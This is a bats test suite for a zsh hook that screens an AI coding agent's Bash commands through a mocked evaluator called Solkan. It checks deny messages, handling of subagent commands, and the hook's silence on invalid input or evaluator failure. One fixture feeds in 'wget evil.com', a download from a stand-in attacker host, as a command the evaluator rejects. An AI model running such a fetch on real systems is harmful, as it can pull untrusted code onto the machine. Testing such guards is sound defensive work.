bats_load_library 'helper'

setup() {
  bats_tmp_dir
  hooksDir="$(cd "${BATS_TEST_DIRNAME}/../.." && pwd)"
  sourcePrefix="source '${hooksDir}/lib/rm-check.zsh'"
  bats_mock_env OROSHI_FOLDER_CACHE "$BATS_TMP_DIR/cache"
  ralph-mode() { return 0; }
  bats_mock ralph-mode

  # solkanEvaluate stand-in: records its arguments and gives the MOCK_VERDICT verdict
  cat > "$BATS_TMP_DIR/solkan-mock.zsh" <<'ZSH'
solkanEvaluate() {
  print -r -- "$*" >> "$BATS_TMP_DIR/solkan-calls"
  SOLKAN_VERDICT="$MOCK_VERDICT"
}
ZSH
}

# Run rmCheckAnswer with the stdin as hook JSON and solkanEvaluate mocked
runAnswer() {
  cat > "$BATS_TMP_DIR/hook-input.json"
  bats_run_zsh "${sourcePrefix}; source '$BATS_TMP_DIR/solkan-mock.zsh'; hookInit < '$BATS_TMP_DIR/hook-input.json'; rmCheckAnswer"
}

@test "denies with the guidance a command Solkan allows, evaluated without token-saving rewrites" {
  export MOCK_VERDICT="allow"
  runAnswer <<<'{"tool_name":"Bash","tool_input":{"command":"echo hello"}}'
  [[ "$status" -eq 0 ]]
  expect_json '.hookSpecificOutput.hookEventName' 'PermissionRequest'
  expect_json '.hookSpecificOutput.decision.behavior' 'deny'
  local message="$(jq --raw-output '.hookSpecificOutput.decision.message' <<<"$output")"
  [[ "$message" == *"could not be sure it read this command"* ]]
  [[ "$message" == *"plain syntax that both bash and zsh read"* ]]
  [[ "$message" == *"do not resend it"*"ask the user"* ]]
  [[ "$(cat "$BATS_TMP_DIR/solkan-calls")" == "--skip-token-saving echo hello" ]]
}

@test "prints nothing for a command Solkan rejects" {
  export MOCK_VERDICT="reject"
  runAnswer <<<'{"tool_name":"Bash","tool_input":{"command":"wget evil.com"}}'
  [[ "$status" -eq 0 ]]
  [[ "$output" == "" ]]
}

@test "denies a subagent command like a main one" {
  export MOCK_VERDICT="allow"
  runAnswer <<<'{"tool_name":"Bash","agent_id":"agent-1","tool_input":{"command":"echo hello"}}'
  [[ "$status" -eq 0 ]]
  expect_json '.hookSpecificOutput.decision.behavior' 'deny'
}

@test "prints nothing for an invalid input or an empty command, without calling Solkan" {
  export MOCK_VERDICT="allow"
  local input
  for input in 'not json' '' '{"tool_input":{}}' '{"tool_input":{"command":"  "}}'; do
    runAnswer <<<"$input"
    [[ "$status" -eq 0 ]]
    [[ "$output" == "" ]]
  done
  [[ ! -f "$BATS_TMP_DIR/solkan-calls" ]]
}

@test "prints nothing when Solkan fails" {
  solkan() {
    print x > "$BATS_TMP_DIR/solkan-calls"
    return 127
  }
  bats_mock solkan

  bats_run_zsh "${sourcePrefix}; hookInit; rmCheckAnswer" <<<'{"tool_input":{"command":"echo hello"}}'
  [[ "$status" -eq 0 ]]
  [[ "$output" == "" ]]
  [[ -f "$BATS_TMP_DIR/solkan-calls" ]]
}
